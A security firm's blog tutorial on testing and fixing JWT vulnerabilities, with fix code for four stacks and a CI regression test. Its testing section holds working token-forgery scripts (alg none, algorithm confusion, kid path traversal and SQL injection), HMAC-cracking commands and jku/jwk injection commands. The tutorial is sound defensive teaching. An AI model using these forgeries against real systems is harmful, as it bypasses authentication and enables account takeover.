# JWT Vulnerabilities: How to Test and Fix - AppSec Labs

Source URL: https://appsec-labs.com/jwt-vulnerabilities/
Scraped: 2026-12-24

---

[Home](https://appsec-labs.com/)
/ [Blog](https://appsec-labs.com/blog/)
/ JWT Vulnerabilities and How to Test Them…

Application Security

# JWT Vulnerabilities and How to Test Them (2026)

How to test JSON Web Tokens: unchecked signatures, alg none, algorithm confusion, weak HMAC secrets, kid / jwk / jku injection and claim checks - with copyable steps, fixes and a CI test.

December 17, 202614 min read

A JWT (JSON Web Token) vulnerability is any way to make a server accept a token it did not issue or should no longer accept: a signature that is never checked, an algorithm the attacker picks, a guessable secret, a key the token itself supplies, or claims nobody validates. The one-line test: change a claim and see whether the API still answers. The one-line fix: verify every token with a pinned algorithm and key, then check its claims.

**Contents**

- [What a JWT vulnerability is](https://appsec-labs.com/jwt-vulnerabilities/#what-it-is)
- [Where JWT flaws hide](https://appsec-labs.com/jwt-vulnerabilities/#where-it-hides)
- [How to test a JWT, step by step](https://appsec-labs.com/jwt-vulnerabilities/#how-to-test)
- [Real issue or false positive?](https://appsec-labs.com/jwt-vulnerabilities/#real-or-false-positive)
- [How to fix JWT vulnerabilities in four stacks](https://appsec-labs.com/jwt-vulnerabilities/#how-to-fix)
- [A regression test for CI](https://appsec-labs.com/jwt-vulnerabilities/#regression-test)
- [Tools](https://appsec-labs.com/jwt-vulnerabilities/#tools)
- [Mistakes that keep JWT flaws open](https://appsec-labs.com/jwt-vulnerabilities/#mistakes)
- [Questions](https://appsec-labs.com/jwt-vulnerabilities/#questions)

## What a JWT vulnerability is

A JWT is three base64url parts joined by dots: a header (the algorithm and, often, a key ID), the claims (who the user is, what they may do, when the token expires) and a signature over the first two. The format is defined in [RFC 7519](https://datatracker.ietf.org/doc/html/rfc7519). The signature is the only thing that stops a holder from rewriting the claims, so every attack below is a way around it. MITRE files the root cause as [CWE-347, improper verification of a cryptographic signature](https://cwe.mitre.org/data/definitions/347.html).

The most common version needs no cryptography at all. Here the code reads the claims and never checks the signature:

```
// GET /api/admin/users  (vulnerable)
app.get("/api/admin/users", async (req, res) => {
  const token = (req.headers.authorization || "").replace(/^Bearer /, "");
  const claims = jwt.decode(token);        // decode() reads the claims, it never checks the signature
  if (!claims || claims.role !== "admin") return res.sendStatus(403);
  res.json(await db.users.list());
});
```

In jsonwebtoken (Node), `jwt.decode()` does not verify anything; `jwt.verify()` does. Other libraries differ: PyJWT's `jwt.decode()` verifies the signature unless you turn that off, so check what your own library's decode call does before you trust it. A decode that skips the check, used on input, lets anyone write `"role": "admin"` into their own token. The other classes are subtler: the verifier runs, but with an algorithm, a key or a set of claims that the attacker controls. The [JWT best current practices (RFC 8725)](https://datatracker.ietf.org/doc/html/rfc8725) list most of them, and the [PortSwigger Web Security Academy](https://portswigger.net/web-security/jwt) has practice labs for each.

For a worked example of a server that trusted a token too far, see [the JWT client-trust admin bypass](https://appsec-labs.com/jwt-client-trust-admin-bypass/).

## Where JWT flaws hide

- **The header**: `alg` (which algorithm to verify with), `kid` (which key), and `jku`, `jwk`, `x5u`, `x5c` (where to get the key). Every one of these is attacker input until the signature has been verified.
- **The claims**: `exp`, `nbf`, `aud`, `iss`, `sub`, and application claims such as `role`, `tenant` or `scope`.
- **The secret or key**: a short HMAC secret, a default from a tutorial, one secret shared by staging and production, or a key committed to the repository or shipped in a mobile app.
- **Second services**: the gateway verifies the token, then an internal service decodes it again and trusts it, or a new microservice copies the claims without checking anything.
- **The lifecycle**: tokens valid for days, logout that only deletes the browser's copy, a role change that the old token still carries, refresh tokens that never rotate.
- **Storage and transport**: tokens in `localStorage`, in URLs (where logs and Referer headers keep them), or in cookies without `HttpOnly` and `Secure`.

If the API also signs whole requests (an HMAC over the body, or a custom signature header), the token is only half of the job: the Hackvertor guides show how to keep re-signing tampered requests in Burp, in [part 1](https://appsec-labs.com/advanced-testing-of-web-application-with-custom-message-signing-using-hackvertor-part-1/) and [part 2](https://appsec-labs.com/a-guide-for-advanced-message-protected-api-hacking-using-hackvertor-and-burp-part-2/).

## How to test a JWT, step by step

You need one valid token per role, a request that needs authentication and returns something user-specific (`/api/me` is ideal), and a way to tell a refusal from success. Work on a test environment where you can, and never paste production tokens into an online decoder.

### 1\. Decode the token

Read the header and the claims locally:

```
python3 - "$TOKEN" <<'EOF'
import base64, json, sys
for part in sys.argv[1].split(".")[:2]:
    print(json.dumps(json.loads(base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))), indent=2))
EOF
```

A typical result:

```
{"alg": "RS256", "typ": "JWT", "kid": "2026-07"}
{"sub": "1042", "role": "user", "aud": "api.example.com",
 "iss": "https://auth.example.com/", "iat": 1797000000, "exp": 1797000900}
```

Note the algorithm, the `kid`, which claims carry authorization (`role` here), and the lifetime: this token lives 900 seconds. An `HS` algorithm means a shared secret you can try to crack; `RS`, `PS` or `ES` means a public key you can try to find.

### 2\. Is the signature checked at all?

Build three variants of the token: a changed claim with the old signature, a changed claim with no signature, and `alg` set to `none` in the spellings that naive filters miss:

```
python3 - "$TOKEN" <<'EOF'
import base64, json, sys
def seg(d): return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=").decode()
head, body, sig = sys.argv[1].split(".")
claims = json.loads(base64.urlsafe_b64decode(body + "=" * (-len(body) % 4)))
claims["role"] = "admin"
print(head + "." + seg(claims) + "." + sig)   # 1. changed claims, the old signature
print(head + "." + seg(claims) + ".")         # 2. changed claims, no signature at all
for alg in ("none", "None", "NONE", "nOnE"):   # 3. alg none, in the spellings filters forget
    print(seg({"alg": alg, "typ": "JWT"}) + "." + seg(claims) + ".")
EOF
```

Save the output to `forged.txt` and send each one:

```
while read -r t; do
  printf '%s  %s\n' "$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $t" "$BASE/api/me")" "${t:0:40}"
done < forged.txt
```

Every line must be 401. A 200 for the first variant means the signature is ignored; a 200 for the `none` variants means the verifier lets the header choose the algorithm. Test every service that accepts the token, not only the main API: the export service and the websocket endpoint often have their own, older check.

### 3\. Try to crack an HMAC secret

For HS256, HS384 and HS512 tokens the secret can be attacked offline, without sending a single request. Use [hashcat](https://github.com/hashcat/hashcat) mode 16500 with a list of secrets seen in real code, such as [jwt-secrets](https://github.com/wallarm/jwt-secrets):

```
echo -n "$TOKEN" > jwt.txt
hashcat -a 0 -m 16500 jwt.txt jwt.secrets.list     # 16500 = JWT: HS256, HS384, HS512
hashcat -m 16500 jwt.txt --show                     # prints token:secret once cracked
# the same with jwt_tool
python3 jwt_tool.py "$TOKEN" -C -d jwt.secrets.list
```

A cracked secret means anyone can mint any token, for any user, until the secret is rotated. It is worth checking the obvious ones too: an empty secret, `secret`, the app's name, and the value from the framework's tutorial.

### 4\. Algorithm confusion (RS256 to HS256)

When the server signs with RS256, find its public key. It is public by design, usually in a JWKS document:

```
curl -s "$BASE/.well-known/jwks.json" | jq '.keys[] | {kid, kty, alg, use}'
# other common places: /jwks.json, /oauth2/jwks, /.well-known/openid-configuration -> "jwks_uri"
```

Convert the key to PEM (Burp's JWT Editor extension does it from the key's context menu), then sign a token with HS256 and use the PEM bytes as the HMAC secret. A verifier that takes the algorithm from the header and passes the same key variable to HMAC accepts it. The [PortSwigger write-up of algorithm confusion](https://portswigger.net/web-security/jwt/algorithm-confusion) covers the details. The bytes must match the server's copy exactly, so try both the X.509 (`BEGIN PUBLIC KEY`) and the PKCS#1 (`BEGIN RSA PUBLIC KEY`) forms, with and without a trailing newline. If no key is published, [rsa\_sign2n](https://github.com/silentsignal/rsa_sign2n) can derive candidate public keys from two tokens signed by the server. One small signer covers this test and the two `kid` tests that follow:

```
# forge.py - test tokens only: sign a chosen header and claims with HS256 and a chosen key
import base64, hashlib, hmac, json

def seg(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def forge(header, claims, key: bytes) -> str:
    signing_input = (seg(json.dumps(header, separators=(",", ":")).encode()) + "."
                     + seg(json.dumps(claims, separators=(",", ":")).encode()))
    return signing_input + "." + seg(hmac.new(key, signing_input.encode(), hashlib.sha256).digest())

claims = {"sub": "1042", "role": "admin", "aud": "api.example.com", "exp": 1893456000}
# RS256 -> HS256: the server's public key, as PEM bytes, becomes the HMAC secret
print(forge({"alg": "HS256", "typ": "JWT"}, claims, open("public.pem", "rb").read()))
# kid path traversal: /dev/null reads as an empty key ("" and "\0" pad to the same HMAC key)
print(forge({"alg": "HS256", "kid": "../../../../../../../dev/null"}, claims, b""))
# kid in a SQL lookup: make the query return a key you chose
print(forge({"alg": "HS256", "kid": "x' UNION SELECT 'pwned'-- -"}, claims, b"pwned"))
```

### 5\. Header injection: kid, jwk, jku, x5u

The `kid` value often reaches a file path or a database query that loads the key. Pointing it at `/dev/null` gives an empty key; a SQL injection in it can return a key you chose. Both are in the signer above. The other header fields tell the server where to get the key: an embedded `jwk` or `x5c` carries the attacker's own key, and `jku` or `x5u` points to a URL the attacker hosts. [jwt\_tool](https://github.com/ticarpi/jwt_tool) automates both:

```
# embedded jwk: the token carries its own public key (jwt_tool generates the key pair)
python3 jwt_tool.py "$TOKEN" -X i -I -pc role -pv admin
# jku: point the verifier at a key set you host, then watch your server log for the fetch
python3 jwt_tool.py "$TOKEN" -X s -ju "https://keys.your-test-host.example/jwks.json" -I -pc role -pv admin
```

Watch your server log even when the token is refused. A request from the target to your `jku` URL is a server-side request forgery on its own, and an allow-list that checks only the prefix of the URL can often be passed with an open redirect on the trusted host. For ES256 tokens, also send a signature of all zero bytes: in 2022, CVE-2022-21449 made Java 15 to 18 accept it.

### 6\. Claims and lifetime

With a correctly signed token, check what the server does with the claims. Collect tokens that should fail: an expired one, one issued for another API (`aud`), one from the staging environment, one captured before logout, and one from before a password change:

```
# every one of these must be refused (401) by every service that accepts tokens
for t in "$EXPIRED" "$OTHER_AUDIENCE" "$STAGING_TOKEN" "$AFTER_LOGOUT" "$AFTER_PASSWORD_CHANGE"; do
  curl -s -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $t" "$BASE/api/me"
done
```

A staging token that works in production means the two environments share a key. A token that still works after logout means logout is cosmetic. Also change your role or remove your access with a second account, then reuse the old token: if it keeps the old rights until it expires, the expiry is your real revocation time.

### 7\. Where the token lives

In the browser's developer tools, look for the token in `localStorage`, `sessionStorage` and the cookie jar. A token readable by page scripts turns any cross-site scripting bug into account takeover. A token in a URL ends up in server logs, proxies and Referer headers.

The same tests at a glance:

| Test | What to change | A safe verifier answers |
| --- | --- | --- |
| Signature checked at all? | a claim changed, the old signature kept; or the signature removed | 401 |
| alg none | `"alg": "none"`, also `None`, `NONE`, `nOnE`; empty signature | 401 |
| Weak HMAC secret | crack offline: `hashcat -m 16500` | not crackable |
| Algorithm confusion | `"alg": "HS256"`, signed with the RS256 public key | 401 |
| kid path traversal | `"kid": "../../../../dev/null"`, signed with an empty key | 401 |
| kid injection | `"kid": "x' UNION SELECT 'pwned'-- -"`, signed with `pwned` | 401 and no database error |
| jwk / jku / x5u / x5c | a key, a key URL or a certificate of yours in the header | 401 and no outbound request |
| ECDSA zero signature | an ES256 token whose signature is all zero bytes | 401 |
| Lifetime | `exp` in the past, or removed | 401 |
| Audience and issuer | a token issued for another API, tenant or environment | 401 |

A forged token that works is only the start: the claims it carries decide what an attacker can reach. Pair it with object-level checks (see the [two-account method for IDOR](https://appsec-labs.com/how-to-test-for-idor/)), and cover the rest of the interface with the [API security testing checklist](https://appsec-labs.com/api-security-testing-checklist/).

## Real issue or false positive?

- **Did the endpoint check the token at all?** A public endpoint answers 200 to any token. Use an endpoint that returns 401 with no token, and confirm the response belongs to the identity in your forged claims.
- **Is the token the session?** Some apps send a JWT but authorise by a separate session cookie. Remove the cookie and repeat.
- **A readable payload is not a vulnerability.** Signed JWTs are meant to be decodable. It becomes one only when the claims hold data the holder should not see.
- **Decoding in the frontend is fine.** A single-page app that reads the claims to show the user's name is not the bug; a server that does the same is.
- **A long lifetime is a weakness, not a break-in.** Report it with the revocation gap it creates, not as an authentication bypass.
- **A cracked secret is real** even if you never send a forged token: prove it by signing a token for your own test user and showing it is accepted.

## How to fix JWT vulnerabilities in four stacks

The rules are the same everywhere: verify, never just decode; pin the algorithm on the server; take the key from configuration, never from the token; require and check `exp`, `aud` and `iss`; keep access tokens short-lived. The [OWASP JWT cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html) has more detail.

### Node.js (jsonwebtoken)

```
const jwt = require("jsonwebtoken");

const claims = jwt.verify(token, publicKey, {
  algorithms: ["RS256"],                  // pinned here, never read from the token
  issuer: "https://auth.example.com/",
  audience: "api.example.com",
  clockTolerance: 30,                     // seconds of clock skew, no more
});
```

### Python (PyJWT) with key rotation

```
import jwt  # PyJWT

KEYS = {"2026-01": load_pem("keys/2026-01.pub.pem"), "2026-07": load_pem("keys/2026-07.pub.pem")}

def verify(token: str) -> dict:
    key = KEYS.get(jwt.get_unverified_header(token).get("kid"))   # kid = a lookup key, never a path or a query
    if key is None:
        raise jwt.InvalidTokenError("unknown kid")
    return jwt.decode(token, key, algorithms=["RS256"], audience="api.example.com",
                      issuer="https://auth.example.com/", leeway=30,
                      options={"require": ["exp", "iat", "sub"]})
```

### Java (Spring Security resource server)

```
@Bean
JwtDecoder jwtDecoder() {
    NimbusJwtDecoder decoder = NimbusJwtDecoder
        .withJwkSetUri("https://auth.example.com/.well-known/jwks.json")   // fixed in config, not in the token
        .jwsAlgorithm(SignatureAlgorithm.RS256)
        .build();
    OAuth2TokenValidator<Jwt> audience = new JwtClaimValidator<List<String>>(
        JwtClaimNames.AUD, aud -> aud != null && aud.contains("api.example.com"));
    decoder.setJwtValidator(new DelegatingOAuth2TokenValidator<>(
        JwtValidators.createDefaultWithIssuer("https://auth.example.com/"), audience));
    return decoder;
}
```

### C\# (ASP.NET Core)

```
builder.Services.AddAuthentication(JwtBearerDefaults.AuthenticationScheme)
    .AddJwtBearer(o =>
    {
        o.Authority = "https://auth.example.com/";      // signing keys from the issuer's metadata
        o.TokenValidationParameters = new TokenValidationParameters
        {
            ValidIssuer = "https://auth.example.com/",
            ValidAudience = "api.example.com",
            ValidateIssuer = true,
            ValidateAudience = true,
            ValidateLifetime = true,
            RequireSignedTokens = true,
            ValidAlgorithms = new[] { SecurityAlgorithms.RsaSha256 },
            ClockSkew = TimeSpan.FromSeconds(30),
        };
    });
```

### Keys and secrets

Prefer an asymmetric algorithm (RS256, PS256, ES256 or EdDSA) as soon as more than one service verifies tokens, so only the issuer holds the signing key. If you use HS256, generate the secret, never type it:

```
# an HS256 secret: 32 random bytes from a CSPRNG, one per environment, kept in the secret store
openssl rand -base64 32
```

Use a separate key for every environment, rotate keys with a `kid` that is only ever a lookup in a fixed map, and treat a leaked key as a full reset: new key, every session signed out. For logout and role changes, keep access tokens to minutes and rotate refresh tokens on every use; if a token must die at once, keep a deny list of `jti` values until they expire.

## A regression test for CI

Pin the verifier's behaviour with forged tokens that must always fail. The test needs no network and catches a library upgrade or a refactor that loosens the check:

```
import base64, hashlib, hmac, json, time
import pytest

def seg(d): return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=").decode()

def hs256(header, claims, key: bytes) -> str:
    signing_input = seg(header) + "." + seg(claims)
    sig = base64.urlsafe_b64encode(hmac.new(key, signing_input.encode(), hashlib.sha256).digest()).rstrip(b"=")
    return signing_input + "." + sig.decode()

CLAIMS = {"sub": "1043", "role": "admin", "aud": "api.example.com",
          "iss": "https://auth.example.com/", "exp": int(time.time()) + 600}
FORGED = {
    "alg none": seg({"alg": "none", "typ": "JWT"}) + "." + seg(CLAIMS) + ".",
    "public key as HMAC secret": hs256({"alg": "HS256"}, CLAIMS, open("tests/keys/public.pem", "rb").read()),
    "guessable secret": hs256({"alg": "HS256"}, CLAIMS, b"secret"),
}

@pytest.mark.parametrize("name", FORGED)
def test_forged_token_is_refused(client, name):
    r = client.get("/api/me", headers={"Authorization": "Bearer " + FORGED[name]})
    assert r.status_code == 401, name

def test_expired_and_foreign_audience_are_refused(client, make_token):   # make_token signs with the real key
    for extra in ({"exp": int(time.time()) - 60}, {"aud": "billing.example.com"}):
        r = client.get("/api/me", headers={"Authorization": "Bearer " + make_token(**extra)})
        assert r.status_code == 401, extra
```

Run the same cases against every service that accepts tokens, not only the one that issues them.

## Tools

- **[jwt\_tool](https://github.com/ticarpi/jwt_tool)**: decodes, tampers, cracks and runs the known attacks (`-X a` alg none, `-X k` key confusion, `-X i` embedded JWKS, `-X s` spoofed JWKS URL).
- **JWT Editor** for Burp Suite: edits and re-signs tokens inside Repeater, generates keys and runs the embedded-JWK and confusion attacks.
- **[hashcat](https://github.com/hashcat/hashcat)** (mode 16500) with the [jwt-secrets](https://github.com/wallarm/jwt-secrets) wordlist for HMAC secrets.
- **[rsa\_sign2n](https://github.com/silentsignal/rsa_sign2n)**: recovers RSA public keys from two signed tokens.
- **A few lines of Python**: the decoder and the signer above, easy to keep in a repository next to the tests.

## Mistakes that keep JWT flaws open

- Calling a decode that does not verify (jsonwebtoken's `jwt.decode()`, or PyJWT with signature verification turned off) where a verifying call was meant, or verifying in the gateway and decoding again, unchecked, behind it.
- Passing the token's own `alg` to the verifier, or one key variable to both RSA and HMAC code paths.
- A short or copied HMAC secret, or the same secret in staging and production.
- Using `kid` as a file path or inside a query, or fetching keys from `jku` / `x5u` URLs the token names.
- Not checking `aud`, so a token for one API opens another.
- Access tokens valid for days, and a logout that only clears the browser.
- Authorising from claims alone for sensitive actions, when the role in the database has already changed.
- Logging full tokens, or pasting production tokens into online decoders.

## Questions

### Is the alg none attack still a problem?

Rarely in a mainstream library with default settings, which refuse `none` unless you ask for it. It still turns up in hand-written verifiers, in services that only decode the token, and in libraries configured to accept whatever algorithm the header names. It takes one request to test, so test it.

### What is a JWT algorithm confusion attack?

The server signs tokens with RS256 (a private key) and verifies them with the public key. If the verifier lets the token choose the algorithm, an attacker signs a token with HS256 and uses the public key, which is public, as the HMAC secret. A verifier that runs HMAC with that same key accepts the forged token.

### Is a JWT encrypted?

A normal JWT (a JWS) is signed, not encrypted. Anyone holding it can base64url-decode the header and the claims. Never put secrets or personal data in it that the holder should not read; use JWE if the claims must stay confidential.

### Where should a web app store a JWT?

In an `HttpOnly`, `Secure`, `SameSite` cookie, so page scripts cannot read it, together with CSRF protection for state-changing requests. Anything in `localStorage` is readable by any script that runs on the page, including injected ones.

### How long should a JWT be valid?

Minutes, not days: 5 to 15 minutes for an access token is common, with a refresh token that is rotated on every use and can be revoked. A long-lived JWT cannot be taken back after logout or a password change unless the server keeps a deny list.

### How do you crack a JWT secret?

Offline. Save the token to a file and run `hashcat -m 16500` against a wordlist of known JWT secrets. It works only on HMAC tokens (HS256, HS384, HS512) and only when the secret is guessable; a random 256-bit secret is out of reach.

**Want a security engineer to test your web app or API and verify every finding by hand?**

The Web App Pentest covers one web app or one API · up to three kinds of user.

[See what the Web App Pentest includes](https://appsec-labs.com/web-app-pentest/) · [Read a sample report](https://appsec-labs.com/sample-report/)

_Test only systems you are authorised to test._

Keep reading

## More from the blog

[Application Security\
**How to Review a Vendor Penetration Test Report and Its Letter of Attestation** \
A reviewer's guide to a vendor's penetration test: the scope it should cover, the parts of a credible report, what a letter…\
Read it](https://appsec-labs.com/how-to-review-a-vendor-penetration-test-report/) [Application Security\
**Vibe Coding Security Checklist: 14 Checks Before You Launch (2026)** \
Fourteen checks for an AI-built app before launch: keys, database rules, two-account reads and writes, admin and server functions, files, payments, XSS,…\
Read it](https://appsec-labs.com/vibe-coding-security-checklist/) [Application Security\
**Race Condition Vulnerability: How to Test and Fix It (2026)** \
Race coupons, balances and limits with the single-packet attack, read the end state, then fix the check-then-act handler with an atomic update,…\
Read it](https://appsec-labs.com/race-condition-vulnerability/)

## Tell us what the system does and what worries you.

If a penetration test is not what you need yet, we will say so.

[Book a scoping call](https://appsec-labs.com/contact_us/) [Get a price in 2 minutes](https://appsec-labs.com/pricing/#calculator) [See the test catalogue](https://appsec-labs.com/attack-and-tests/)